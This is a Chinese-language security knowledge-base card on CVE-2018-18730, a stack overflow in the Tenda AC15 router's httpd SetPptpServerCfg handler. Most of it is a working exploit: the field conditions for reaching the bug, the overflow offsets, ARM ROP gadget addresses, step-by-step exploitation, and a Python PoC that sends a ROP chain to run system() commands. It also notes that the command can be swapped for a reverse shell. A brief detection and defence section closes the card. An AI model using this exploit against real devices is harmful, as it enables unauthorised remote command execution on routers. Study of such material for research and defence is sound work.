---
id: binary-pwn-stack-tenda-ac15-setpptpservercfg-startip-endip-arm-rop
title: Tenda AC15 httpd SetPptpServerCfg startIp/endIp 栈溢出：serverEn=1 + startIp 占位绕过解析条件，偏移 372/404 接 ARM ROP 调 system（CVE-2018-18730）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-setpptpservercfg-startip-endip-arm-rop
tags:
- iot
- router
- tenda
- httpd
- stack-overflow
- arm
- uclibc
- rop
- ret2libc
- cve
cve:
- CVE-2018-18730
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1036
  verified_at: '2026-12-10T09:14:03+08:00'
  notes: 已对照原文并核图46/47：serverEn 只能为1（条件3）、startIp/endIp 均非空、最终两处 sscanf != 4 进入溢出点，偏移 372/404 与 exp 一致；修正两处：删去本节 exp 不存在之 system→puts 笔误说法（笔误实为 addressNat 节），PoC 中 startIp 占位改为正常点分 IP 1.1.1.1 以符合原文选 endIp 时 startIp 需 xx.xx.xx.xx 的要求。dedup 与 setMacFilterCfg 卡相似度 0.9476 但路由/参数/偏移/CVE 不同，dedup_review 理由成立；未验证：未运行 PoC
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-setpptpservercfg-startip-endip-arm-rop/
draft: false
kb_aliases:
- CVE-2018-18730
- Tenda AC15 SetPptpServerCfg
- startIp 溢出
- endIp 溢出
- /goform/SetPptpServerCfg
- Tenda httpd ARM ROP
---

## 一句话结论

Tenda AC15 的 `httpd` 在处理 `POST /goform/SetPptpServerCfg` 时，把 `startIp`/`endIp` 解析进固定大小的栈缓冲区且不校验长度：实测 `startIp` 偏移 372、`endIp` 偏移 404 即可覆盖返回地址；用 `serverEn=1` 进入 VPN 配置分支、让 `startIp` 取 `a.b.` 一类"像 IP 但格式不完整"的值使解析条件按"不匹配 4 段"判真（原文：满足条件 3 可自动绕过条件 2），再用 ARM ret2libc（`pop {r3,pc}` → `system` → `mov r0,sp; blx r3` → 命令）即可任意命令执行；打 `endIp` 时 `startIp` 需填 `xx.xx.xx.xx` 形式以保持通过。

## 原理

- **入口与条件**：`/goform/SetPptpServerCfg` 的请求体字段（`serverEn`、`startIp`、`endIp` 等）先经过分支条件判断；原文调试得出：满足条件 3 时条件 2 自动成立，而最后的 `sscanf` 只要**匹配段数不足 4**即判定为真，因此用 `serverEn=1` + 形如 `a.b.` 的 `startIp` 即可走到溢出代码。
- **溢出**：`startIp`/`endIp` 被复制/格式化到栈上固定缓冲区，无长度限制；原文用递增长度法测得返回地址距离：`startIp` 372 字节、`endIp` 404 字节。
- **控制流**：覆盖返回地址后用 uClibc 的 ret2libc：`libc_base = puts实际地址 - puts偏移(0x35cd4)`；`gadget1 = libc_base + 0x18298`（`pop {r3, pc}`）把 `system` 弹入 r3、把 `gadget2 = libc_base + 0x40cb8`（`mov r0, sp; blx r3`）作为 pc；sp 指向紧随其后的命令字符串，`r0` 因此指向命令，`blx r3` 调用 `system(cmd)`。
- **ARM/Thumb 细节**：栈上弹出到 PC 的值最低位会写入 CPSR.T（决定 Thumb 状态），PC 自身 LSB 置 0；若目标函数为 Thumb 地址且 T 位为 1，需对地址 +1 还原。
- **前提**：固件以 qemu-arm-static chroot 模拟（需先 patch 网络等待死循环并用 br0 绑定 httpd，见关联卡）；真实设备上需能访问其管理面且 httpd 以 root 运行。

## 触发条件

- 目标为 Tenda AC15（原文复现固件 V15.03.1.16，qemu-user 模拟；同代码分支的其他 AC 型号可能同样存在）。
- `httpd` 管理端口可达（`/goform/SetPptpServerCfg` 路由存在、无需强认证或已获得会话）。
- `httpd` 以 root 运行、uClibc 版本与原文一致或可重算 gadget/libc 偏移。
- 未开栈保护（无 canary），或溢出路径不受 canary 检查。

## 利用步骤

1. 用 qemu-user chroot 模拟固件（patch 网络等待死循环、br0 绑定 httpd），确认管理页可访问（见 [[code-analysis-reverse-firmware-arm32-qemu-user-chroot-patch-br0]]）。
2. 在 IDA 中定位 `/goform/SetPptpServerCfg` 处理函数与 `startIp`/`endIp` 的复制点，确认进入分支所需字段（`serverEn=1`、`startIp` 占位格式）与最后 `sscanf` 的匹配条件。
3. 用递增 `a` 长度测返回地址偏移：`startIp` ≈ 372、`endIp` ≈ 404。
4. 泄露/推算 libc 基址：`libc_base = puts_addr - libc.sym["puts"]`（样本偏移 0x35cd4）。
5. 构造 payload：`padding(372 或 404) + p32(gadget1) + p32(system) + p32(gadget2) + b"cmd"`，打 `endIp` 时 `startIp` 填 `xx.xx.xx.xx`；POST 到 `/goform/SetPptpServerCfg`（`serverEn=1`）。
6. 在目标上执行 `echo hello bkbqwq` 等命令验证命令执行（可配合 `-strace`/gdb 确认走到 `system`）。

## PoC

```python
import requests
from pwn import *

url = "http://192.168.72.140/goform/SetPptpServerCfg"
cmd = b"echo hello bkbqwq"
libc_base = 0x40a25cd4 - 0x35cd4          # 原文口径：puts 实际地址 - puts 偏移
gadget1 = libc_base + 0x18298             # pop {r3, pc}
gadget2 = libc_base + 0x40cb8             # mov r0, sp; blx r3
system_addr = libc_base + 0x5a270         # uClibc system（原文样本偏移）

payload_endIp   = b"a.b." + b"a"*404 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd
payload_startIp = b"a.b." + b"a"*372 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd
data = {"serverEn": "1", "endIp": payload_endIp, "startIp": b"1.1.1.1"}   # 打 endIp 时 startIp 用正常点分 IP 占位
requests.post(url=url, cookies={"password": "12345"}, data=data)
```

```text
偏移实测：startIp 372 / endIp 404；本节 exp 的 system 行正常（原文 addressNat/CVE-2018-18708 一节 exp 才把 system 误写为 libc.sym["puts"]）。
ARM 细节：PC 弹出值 bit0 决定 Thumb 状态，必要时地址 +1。
```

## 变体与关联

- 关联：同器件同利用模板的其他入口——[[binary-pwn-stack-tenda-ac15-r7webssecurityhandler-cookie-password-sscanf-arm-rop]]（CVE-2018-5767 Cookie password）、[[binary-pwn-stack-tenda-ac15-setmacfiltercfg-devicelist-strcpy-arm-rop]]（setMacFilterCfg deviceList）、[[binary-pwn-stack-tenda-ac15-addressnat-entrys-mitinterface-sprintf-arm-rop]]（addressNat）、[[binary-pwn-stack-tenda-ac15-setspeedwan-speed-dir-sprintf-arm-rop]]、[[binary-pwn-stack-tenda-ac15-setnetcontrollist-list-strcpy-arm-rop]] 等：同一 `pop {r3,pc}`/`mov r0,sp;blx r3` gadget 与 libc 偏移，仅 sink/入口/偏移不同。
- 关联：qemu 固件模拟与 patch 见 [[code-analysis-reverse-firmware-arm32-qemu-user-chroot-patch-br0]]。
- 变体：可改打 `startIp`（372）或 `endIp`（404）；命令可换成反弹 shell；libc 偏移随固件版本变化。
- 边界：目标固件版本不同则偏移/gadget 需重测；若 httpd 有认证/WAF 长度过滤则入口不可达。

## 检测与防御

- 检测（设备侧/流量侧）：`/goform/SetPptpServerCfg` 请求中出现超过正常 IP 长度的 `startIp`/`endIp`（数百字节、含重复 `a` 或二进制 gadget 地址）、`serverEn=1` 且字段格式异常；httpd 崩溃/重启与异常 POST。
- 防御：升级 Tenda 固件修复版本；管理界面仅限内网/可信 IP，禁止弱口令与未认证访问；对表单字段做长度与 IP 格式校验（`inet_pton`）；以非 root 运行 httpd、开启栈保护（canary/PIE）。
